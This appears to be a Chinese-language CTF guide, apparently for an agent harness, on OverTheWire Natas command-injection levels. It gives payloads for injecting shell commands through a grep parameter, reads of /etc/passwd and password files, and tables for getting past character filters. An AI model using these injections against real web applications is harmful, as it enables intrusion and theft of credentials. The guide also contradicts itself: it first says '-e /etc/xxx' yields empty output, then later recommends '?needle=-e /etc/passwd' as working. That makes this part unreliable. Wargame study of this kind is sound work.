---
source: "harness 自建（Natas 命令执行关卡形态，训练指引阶段一主题）"
version: "1.0"
category: web
---

# Natas：命令执行关卡（输入被拼进命令）
检索词：natas passthru grep 命令注入 过滤


## 识别

源码里出现 `passthru(`、`system(`、`shell_exec(`、`exec(`、`popen(`，
或者 `grep`/`sed`/`awk`/`cat` 之类的命令里**直接拼了用户输入**：

```php
$key = $_REQUEST["needle"];
passthru("grep -i $key dictionary.txt");
```

这类关卡不需要任何路径穿越：输入本身就是命令的一部分。

## 先看输入有没有被引号包住（这决定一切）

| 命令长什么样 | 你的输入 | 能做什么 |
| --- | --- | --- |
| `grep -i $key dictionary.txt` | **没被引号包住** | 能接参数、能接命令：`;cat 文件`、`\ncat 文件`（真实换行）、`&&`、以及劫持 grep 的选项 |
| `grep -i \"$key\" dictionary.txt` | **被引号包住** | 加不了新命令（`;` `|` `&` 换行全都落在引号里）；只剩命令替换 `$( )`，而它的 stdout 会变成搜索词，要靠从替换内部写回外层 stdout |

### 没被引号包住时：三种写法

1. **直接断命令**：`?needle=;cat /etc/natas_webpass/natasN`（先 `?needle=;id` 验证一下）。
2. **换行断开**：引号外的换行才会另起一条命令（JSON 里写 `"\n"`）；
   注意换行后**直接跟命令，不要再写 `;`**。
3. **劫持 grep 自己的选项**：`?needle=-e . /etc/natas_webpass/natasN`
   —— `-e .` 让 pattern 匹配每一行，grep 就把那个口令文件整行打出来，
   文件排在前面，口令就在输出的**最前面**。
   ⚠️ 只写 `-e /etc/xxx` 是不行的：那只是把文件名当成搜索词，输出会是空的
   （要的是 pattern=`-e`、**pattern 内容**=`.`、**文件**=口令文件，三样都要给）。

### 被引号包住时

只剩命令替换 `$( )`；stdout 被 shell 收走当 pattern，页面会显得是空的。
出路见《Natas：命令替换 的 stdout 被吞进 pattern 时的出路》。

## 过滤器拦了什么，决定用什么

| 拦了 | 还能用的 |
| --- | --- |
| 什么都没拦 | `;` `|` `&&` 换行、`$( )`、全部 |
| `;` `|` | **换行**、`$( )`、`$IFS`、劫持命令自己的选项 |
| `;` `|` `&` `\`` `'` `"` | 只剩 `$( )` 与 `$IFS`（引号外的输入还能靠空格拆参数） |

## 注入分隔符

`;` `|` `&` `$()` 都能把一条命令断成两条：

- `?needle=;id` —— 前半条 grep 失败，后半条 `id` 执行；
- `?needle=|id`、`?needle=&&id`、`?needle=$(id)` 同理。

先用 `;id` / `;ls` 验证是否执行了命令，再去读文件。

## 读文件

- `;cat /etc/passwd` —— 看有哪些账号、webuser 的家目录在哪；
- `;cat /etc/natas_webpass/natasN` —— 有些关卡把口令放在这个目录；
- `;ls -la /` 先看目录结构。

## 过滤器拦下了分隔符怎么办

页面回 *Input contains an illegal character!*，说明它只黑掉了某几个符号
（常见：`preg_match('/[;|&]/')`）。换一种断法：

| 过滤了 | 换成 |
| --- | --- |
| `;` `|` | **真实换行**：参数值里放一个换行字符（JSON 里写 `"\n"`），工具编码成 `%0A`，PHP 解码后即换行：`{"needle":"\ncat /etc/passwd"}`——换行后**直接跟命令，不要再写 `;`**（`;` 本身被拦）；字面写 `%0a` 会被二次编码成 `%250a` 而失效 |
| `;` `|` `&` | 反斜杠 `\` + 换行；`$( )` 反引号；`>` 重定向 |
| 上面都拦 | **劫持命令自己的选项**：`grep -i $key file` 里把 pattern 换成 `-e`，即 `?needle=-e /etc/passwd` |

`awk`/`sed`/`find` 也有同类的选项注入。

## 命令自己的参数也能被利用

`grep -i $key dictionary.txt` 里 `$key` 既是 pattern 也是参数位置：
把 pattern 换成 `-e`，就能让 grep 去读别的文件而不带 pattern：

```
?needle=-e /etc/passwd
?needle=-e%20/etc/passwd
```

`awk`、`sed`、`find` 有同类的“选项注入”。

## 注意

- 输出会出现在页面的 `<pre>` 里，**答案通常就在这段输出中**（某一行有口令）；
- 只读文件，不要删除或改动目标上的任何东西。
